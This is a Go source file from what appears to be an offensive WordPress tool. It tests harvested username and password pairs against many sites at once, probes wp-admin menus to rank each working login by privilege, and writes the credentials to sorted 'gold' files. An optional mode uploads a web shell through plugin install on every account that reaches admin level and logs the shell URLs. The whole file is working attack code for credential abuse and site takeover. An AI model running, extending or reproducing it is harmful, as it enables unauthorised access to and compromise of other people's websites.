package main

// Gold hunt: take creds that already log in and work out what the account can
// actually do. A subscriber login is worth nothing for exploitation; an account
// with install_plugins is a shell away. This separates the two before any
// exploit attempt is wasted on it.

import (
	"bufio"
	"context"
	"fmt"
	"io"
	"log"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"
)

const (
	LevelAdmin  = "admin"  // manage_options / install_plugins / edit_themes
	LevelEditor = "editor" // edit_posts + edit_others_posts
	LevelUser   = "user"   // logged in, no useful capability
)

type goldHit struct {
	URL   string
	User  string
	Pass  string
	Level string
	Caps  []string
}

// capabilityMenus maps a wp-admin menu link to the capability it proves.
var capabilityMenus = []struct {
	Path string
	Cap  string
}{
	{"/wp-admin/options-general.php", "manage_options"},
	{"/wp-admin/plugins.php", "install_plugins"},
	{"/wp-admin/plugin-install.php", "install_plugins"},
	{"/wp-admin/theme-editor.php", "edit_themes"},
	{"/wp-admin/plugin-editor.php", "edit_plugins"},
	{"/wp-admin/users.php", "list_users"},
	{"/wp-admin/edit.php", "edit_posts"},
	{"/wp-admin/upload.php", "upload_files"},
	{"/wp-admin/themes.php", "switch_themes"},
}

// adminCapabilities reads the dashboard and reports what the account can reach.
func adminCapabilities(ctx context.Context, s *Session, base string, timeout time.Duration) (string, []string) {
	admin, err := s.Get(ctx, join(base, "/wp-admin/"), timeout)
	if err != nil || admin == nil || admin.Status != 200 {
		return LevelUser, nil
	}
	b := strings.ToLower(admin.Body)

	caps := []string{}
	for _, m := range capabilityMenus {
		if strings.Contains(b, strings.ToLower(m.Path)) {
			dup := false
			for _, c := range caps {
				if c == m.Cap {
					dup = true
				}
			}
			if !dup {
				caps = append(caps, m.Cap)
			}
		}
	}

	has := func(c string) bool {
		for _, x := range caps {
			if x == c {
				return true
			}
		}
		return false
	}

	switch {
	case has("manage_options") || has("install_plugins") || has("edit_themes") || has("edit_plugins"):
		return LevelAdmin, caps
	case has("edit_posts") || has("upload_files"):
		return LevelEditor, caps
	}
	return LevelUser, caps
}

func runGold(file, single string, conc, timeoutS int, wantShells bool) {
	log.SetOutput(io.Discard)
	targets := readTargets(file, single)
	if len(targets) == 0 {
		fmt.Fprintln(os.Stderr, "no targets")
		os.Exit(2)
	}
	if conc < 1 {
		conc = 1
	}
	to := time.Duration(timeoutS) * time.Second

	d := outDir()
	files := map[string]*os.File{}
	writers := map[string]*bufio.Writer{}
	counts := map[string]int{}
	for _, lvl := range []string{LevelAdmin, LevelEditor, LevelUser} {
		f, err := os.OpenFile(filepath.Join(d, "gold-"+lvl+".txt"), os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
		if err != nil {
			fmt.Fprintf(os.Stderr, "cannot write gold-%s: %v\n", lvl, err)
			os.Exit(1)
		}
		files[lvl] = f
		writers[lvl] = bufio.NewWriter(f)
	}

	prog := newProgress(len(targets), isTTY())
	stop := make(chan struct{})
	prog.startTicker(stop)

	var mu sync.Mutex
	jobs := make(chan string)
	var wg sync.WaitGroup
	shells := 0

	for i := 0; i < conc; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for t := range jobs {
				login, _, _ := ParseTarget(t)
				if login == "" {
					continue
				}
				base := baseURL(login)

				var s *Session
				var user, pass string
				for _, c := range ParseTargetCandidates(t) {
					cand := nextSession()
					if WPLogin(context.Background(), cand, base, c.User, c.Pass, to) {
						s, user, pass = cand, c.User, c.Pass
						break
					}
				}

				mu.Lock()
				if s == nil {
					prog.bump(CheckResult{Status: "failed"})
					mu.Unlock()
					continue
				}
				level, caps := adminCapabilities(context.Background(), s, base, to)
				prog.bump(CheckResult{Status: map[bool]string{true: "success", false: "failed"}[level == LevelAdmin]})
				counts[level]++
				line := fmt.Sprintf("%s#%s@%s", login, user, pass)
				if len(caps) > 0 {
					line += "\t" + strings.Join(caps, ",")
				}
				fmt.Fprintln(writers[level], line)
				writers[level].Flush()

				tag, color := "[+] ADMIN ", cGreen
				if level == LevelEditor {
					tag, color = "[~] EDITOR", cYellow
				} else if level == LevelUser {
					tag, color = "[-] USER  ", cDim
				}
				fmt.Printf("  %s %-44s %s %s\n", paint(color, tag), truncate(base, 44),
					paint(cCyan, user+":"+pass), paint(cDim, strings.Join(caps, ",")))
				mu.Unlock()

				if wantShells && level == LevelAdmin {
					res := UploadShellViaPlugin(context.Background(), s, base, to)
					mu.Lock()
					if res.Success {
						shells++
						fmt.Printf("  %s %-40s %s\n", paint(cGreen, "[+] SHELL"), truncate(base, 40), paint(cCyan, res.ShellURL))
						fmt.Fprintf(writers[LevelAdmin], "%s\tSHELL\t%s\n", base, res.ShellURL)
						writers[LevelAdmin].Flush()
					} else {
						fmt.Printf("  %s %-40s %s\n", paint(cRed, "[-] noinstall"), truncate(base, 40), paint(cDim, truncate(res.Error, 50)))
					}
					mu.Unlock()
				}
			}
		}()
	}
	for _, t := range targets {
		jobs <- t
	}
	close(jobs)
	wg.Wait()
	close(stop)
	time.Sleep(250 * time.Millisecond)

	fmt.Printf("\n  %s %d checked · %s %d admin · %s %d editor · %d user · %d shells\n",
		paint(cBold+cWhite, "gold:"), len(targets),
		paint(cGreen, "admin"), counts[LevelAdmin],
		paint(cYellow, "editor"), counts[LevelEditor], counts[LevelUser], shells)
	fmt.Printf("  %s %s/gold-{admin,editor,user}.txt\n", paint(cDim, "files →"), d)
}
